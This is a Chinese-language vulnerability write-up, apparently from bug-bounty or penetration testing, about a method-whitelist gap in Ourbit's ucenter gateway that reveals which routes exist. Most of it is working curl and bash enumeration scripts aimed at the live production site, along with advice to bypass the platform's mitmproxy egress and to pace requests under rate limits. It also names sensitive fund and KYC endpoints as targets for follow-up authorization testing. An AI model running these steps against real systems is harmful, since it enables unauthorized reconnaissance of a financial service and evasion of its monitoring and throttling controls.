# Ourbit ucenter 网关：方法维度白名单缺口 → 路由存在性 oracle

## 结论
网关的 (method, path) 白名单**只登记了 POST**。
同一路径用 GET/PUT/DELETE/PATCH 发出去，不会被网关挡掉，而是直接落到 Spring DispatcherServlet，
返回 `200 | 71–74B`：

```json
{"success":false,"code":500,"msg":"Request method 'GET' not supported"}
```

而**不存在的路径**在非 POST 方法下返回的是网关侧的 401 / 0B。
⇒ 一旦看到 71–74B 的 Spring 风格 JSON，就说明"这个路径在业务层是真实存在的"，
即使它是资金/KYC 类高敏端点。这是一条覆盖全 ucenter 前缀的**存在性 oracle**。

## 前置
- 零账号零 Cookie 零 Token
- **必须直连**：`curl --noproxy '*'`（该 vhost 对平台 mitmproxy 出口 TLS 断连 = 全假阴性）
- 串行 ≥0.92s，避免触发边缘限速
- 固定头：`Accept: application/json`

## 复现
```bash
B='https://www.ourbit.io'
H=(-H 'Content-Type: application/json' -H 'Accept: application/json')

# ① 阴性对照：随机路径，非 POST → 401 / 0B（网关兜底）
curl -sk --noproxy '*' "${H[@]}" \
  -w '\n%{http_code} %{size_download}\n' "$B/ucenter/api/zzzQrandom/x"

# ② 主判据：真实存在的路径，非 POST → 200 / 71–74B Spring 报错
for m in GET PUT DELETE PATCH; do
  for p in /ucenter/api/vip_experience/upload_verification_photo \
           /ucenter/api/vip_experience/submit; do
    printf '%-7s %-52s ' "$m" "$p"
    curl -sk --noproxy '*' -X "$m" "${H[@]}" \
      -o b.txt -w '%{http_code}|%{size_download}' "$B$p"; echo " $(head -c 90 b.txt)"
  done
done

# ③ 正交对照：同一路径用 POST → 401 / 0B（进网关后被鉴权挡下）
curl -sk --noproxy '*' -X POST "${H[@]}" -o /dev/null \
  -w '%{http_code}|%{size_download}\n' "$B/ucenter/api/vip_experience/submit"
```

## 判据（三档互斥）
| 现象 | 含义 |
|---|---|
| 401 / 0B | 网关层挡掉（非 POST 的默认兜底，或 POST 但无会话） |
| 200 / 71–74B `Request method 'X' not supported` | **路由真实存在**（已落到 Spring DispatcherServlet） |
| 404 / SPA HTML（约 9KB） | 该前缀不存在或不是 API（本例 `/api/customer/*` 是 SPA 404） |

## 常见失败原因
- 全 401：用了 POST，或没直连（代理改写）
- 拿到 9KB HTML：打错了前缀（`/api/*` 是前端 SPA 兜底，不是后端网关）
- 全 200/71B：对端没装网关白名单，此打法不成立（此时应直接测未授权访问）
- 429：串行间隔不够

## 价值
仅凭方法维度差异就能枚举出 ucenter 下全部真实资金/KYC 端点（上传实名照片、提交认证等），
再对确认存在的端点做授权测试，命中率远高于盲扫。